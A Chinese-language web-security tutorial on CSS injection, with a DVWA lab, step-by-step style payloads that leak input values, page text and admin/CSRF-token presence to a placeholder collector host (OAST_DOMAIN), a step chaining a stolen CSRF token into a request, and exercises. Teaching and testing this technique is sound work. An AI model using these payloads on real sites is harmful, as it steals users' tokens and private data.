CSS 注入
========================================

本节导学
----------------------------------------
- 学完能做到：在只能注入样式（不能注入脚本）的位置上，用 CSS 选择器与字体请求逐字符读出敏感值，并判断哪些位置属于这一类。
- 前置知识：CSS 属性选择器与 ``url()`` 请求（见 ``xss/sink``）、HTML 属性与 DOM 结构（见 ``xss/index``）。
- 在真实工作中的位置：富文本、邮件模板、可自定义主题的后台，常常把 HTML 过滤得很严，却允许内联样式。这类位置拿不到 ``alert(1)``，但能偷 token、能判定登录状态，报告价值不低于脚本执行。

原理
----------------------------------------
CSS 不执行代码，但它能"根据页面内容决定要不要发一个请求"。
属性选择器可以判断某个元素的属性值以什么字符开头，命中就把 ``background-image`` 指到攻击者的地址，浏览器就会去请求一次。

类比：你蒙着眼睛猜保险箱密码。每猜一个字符就按一下铃，只有猜对的字符才会响。听上几十次，密码就出来了。CSS 选择器就是那个"猜对了才响"的机关。

因果链：

1. 页面允许你插入 ``<style>`` 或 ``style`` 属性内容。
2. 目标值（CSRF token、邮箱、重置码）渲染在某个元素的属性或文本里。
3. 你写一组选择器，每条对应一个候选字符，命中即触发一次外部请求。
4. 攻击者在日志里看到命中的那条，就知道该位字符是什么，逐位推进即可还原完整值。

一句话判据：能注入样式 + 目标值在 DOM 里 + 外部请求不受限制，三点齐备就能读。

分类与判断
----------------------------------------
按读取手法分四类，判据是"目标值是属性还是文本"：

- 属性匹配：目标在 ``value``、``href``、``src`` 一类属性里。判据是选择器 ``[attr^='x']`` 能命中。
- 字体分包：目标在文本节点里，用 ``@font-face`` 配合 ``unicode-range`` 按字符集触发请求。判据是目标文本的字符集已知。
- 存在性探测：只判断"有没有"某个元素或某个类名，不读内容。判据是页面结构随状态变化（登录与否、是否有权限）。
- 时序侧信道：用加载先后推断内容，适合字符集大、请求数受限的场景。

按注入位置分三类：``<style>`` 块内、元素的 ``style`` 属性内、外部样式表或 SVG 内。前两类最常见，第三类需要能控制样式文件。

前置知识速查
----------------------------------------
属性选择器，命中即应用样式：

::

    input[value^='a']      /* 以 a 开头 */
    input[value*='ab']     /* 包含 ab */
    input[value$='z']      /* 以 z 结尾 */
    input[value='abc']     /* 完全等于 */

``url()`` 触发请求，这是唯一的"外带通道"：

::

    #form2 input[value^='a'] { background-image: url(http://OAST_DOMAIN/a); }

``@font-face`` 与 ``unicode-range``，按字符集分包：

::

    @font-face{ font-family:p; src:url(http://OAST_DOMAIN/?A); unicode-range:U+0041; }
    @font-face{ font-family:p; src:url(http://OAST_DOMAIN/?B); unicode-range:U+0042; }

环境准备
----------------------------------------
准备一个允许注入样式的页面，以及一个能记录请求路径的服务（写作 OAST_DOMAIN）：

::

    docker run -d --name cssi-lab -p PORT:80 vulnerables/web-dvwa
    # 任意能回显 <style> 内容的页面都能用，DVWA 的 XSS 页即可

分步实操
----------------------------------------
Step 1：确认样式能被注入且未被转义
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：先塞一条会立刻生效的样式，确认浏览器真的解析了它。

::

    <style>body{background:#f00}</style>
    应看到：页面背景变红

怎么判读：背景变色说明 CSS 通道成立；若页面上出现 ``<style>`` 文本，说明被实体编码，通道不成立。只允许 ``style`` 属性时，用 ``<div style="background:url(...)">`` 同样能测。

Step 2：用属性选择器读 input 的值
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：目标值在表单元素的 ``value`` 里时，逐字符判断前缀。

::

    <style>
        #form2 input[value^='a'] { background-image: url(http://OAST_DOMAIN/a); }
        #form2 input[value^='b'] { background-image: url(http://OAST_DOMAIN/b); }
        #form2 input[value^='c'] { background-image: url(http://OAST_DOMAIN/c); }
    </style>
    <form action="http://example.com" id="form2">
        <input type="text" id="secret" name="secret" value="abc">
    </form>

应看到：OAST_DOMAIN 只收到 ``/a`` 一条请求，说明首字符是 ``a``。下一轮把选择器改成 ``[value^='a']`` 已知前缀加上第二个字符的候选，逐位推进。

怎么判读：一条都不来，通常是选择器没匹配上（id 写错、属性名不是 ``value``），或者目标值根本不在这类属性里，转 Step 3。

Step 3：用 unicode-range 读文本
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：目标在文本节点里时，给这段文本套一个自定义字体，按字符集分包请求。

::

    <style>
    @font-face{ font-family:poc; src:url(http://OAST_DOMAIN/?A); unicode-range:U+0041; }
    @font-face{ font-family:poc; src:url(http://OAST_DOMAIN/?B); unicode-range:U+0042; }
    @font-face{ font-family:poc; src:url(http://OAST_DOMAIN/?C); unicode-range:U+0043; }
    #sensitive-information{ font-family:poc; }
    </style>
    <p id="sensitive-information">AB</p>

应看到：只会收到 ``?A`` 与 ``?B`` 两条请求，``?C`` 不来，说明页面上的字符集是 AB。字符多时可以结合 ``::first-line`` 把范围缩到第一行，或用 ``display:inline-block`` 与宽度差异做二分。

Step 4：存在性探测
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：不需要读内容，只要判断某种状态，用结构选择器即可。

::

    <style>
      #admin-panel { background-image: url(http://OAST_DOMAIN/isadmin); }
      input[name=csrf_token] { background-image: url(http://OAST_DOMAIN/has_csrf); }
    </style>

应看到：命中时对应请求到达，未命中时没有请求。这条常用于判断受害者是否登录、是否属于某角色、页面是否有某块功能。

Step 5：把读到的值用起来
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：读到 CSRF token 后，配合 XSS 或 CSRF 完成一次校验通过的操作，形成完整链。

::

    # 读取思路：对每一位字符跑一轮 Step 2，拼出完整 token
    # 使用：POST /api/profile 且带 X-CSRF-Token: <读到的值>
    应看到：接口返回 200，说明 token 有效

怎么判读：token 通常与会话绑定，必须由受害者的浏览器发出请求才有效，所以这一条通常和站内操作组合，而不是拿到外部重放。

验证与判读
----------------------------------------
成功判据三条：注入的样式确实生效（页面外观有变化）；OAST_DOMAIN 收到的请求路径与某个候选字符一一对应；重复执行结果稳定（同一位字符每次都是同一个请求）。

失败时先查三件事：选择器是否匹配（在控制台用 ``document.querySelector`` 验证）；浏览器是否因为 CSP 的 ``style-src`` 拒绝内联样式（控制台会有拒绝记录）；目标值是否在渲染后才写入（异步填充的属性要等请求完成后再触发样式重算）。

常见坑
----------------------------------------
- 一位一位线性猜。字符集大时请求数爆炸，应先用 ``unicode-range`` 或区间二分缩小范围。
- 忽略浏览器限制。现代浏览器会限制同一元素的背景请求数，必要时换 ``@import`` 或拆多个元素。
- 用 ``expression()``、``url(javascript:)`` 这类老写法。现代浏览器已禁用，别浪费时间。
- 只看 ``value`` 属性。用户输入框里的实时值在 DOM 属性上不更新，读不到后输入的内容。
- 忘记 CSP。``style-src 'self'`` 会让内联样式整段失效，需先看响应头。

练习
----------------------------------------
1. 在本地页面用属性选择器逐字符读出一个固定的 4 位字符串，记录请求数与耗时。
2. 用 ``unicode-range`` 读出页面上 ``<p>`` 里的两个汉字，说明为什么中文字符集要分包。
3. 写一组选择器，判断当前页面是否存在 id 为 ``admin`` 的元素。
4. 综合题：页面只允许 ``style`` 属性注入，且目标 token 在一个 ``<meta>`` 标签的 ``content`` 里。设计读取方案并说明限制。

小结
----------------------------------------
CSS 注入靠"命中才发请求"这一特性读数据；判类看目标在属性还是文本；通道受限时先查 CSP 的 ``style-src``。

参考链接
----------------------------------------
- `Reading Data via CSS Injection <https://curesec.com/blog/article/blog/Reading-Data-by-CSS-Injection-180.html>`_
- `CSS based attack abusing unicode-range <http://mksben.l0.cm/2015/10/css-based-attack-abusing-unicode-range.html>`_
- `MDN: Attribute selectors <https://developer.mozilla.org/en-US/docs/Web/CSS/Attribute_selectors>`_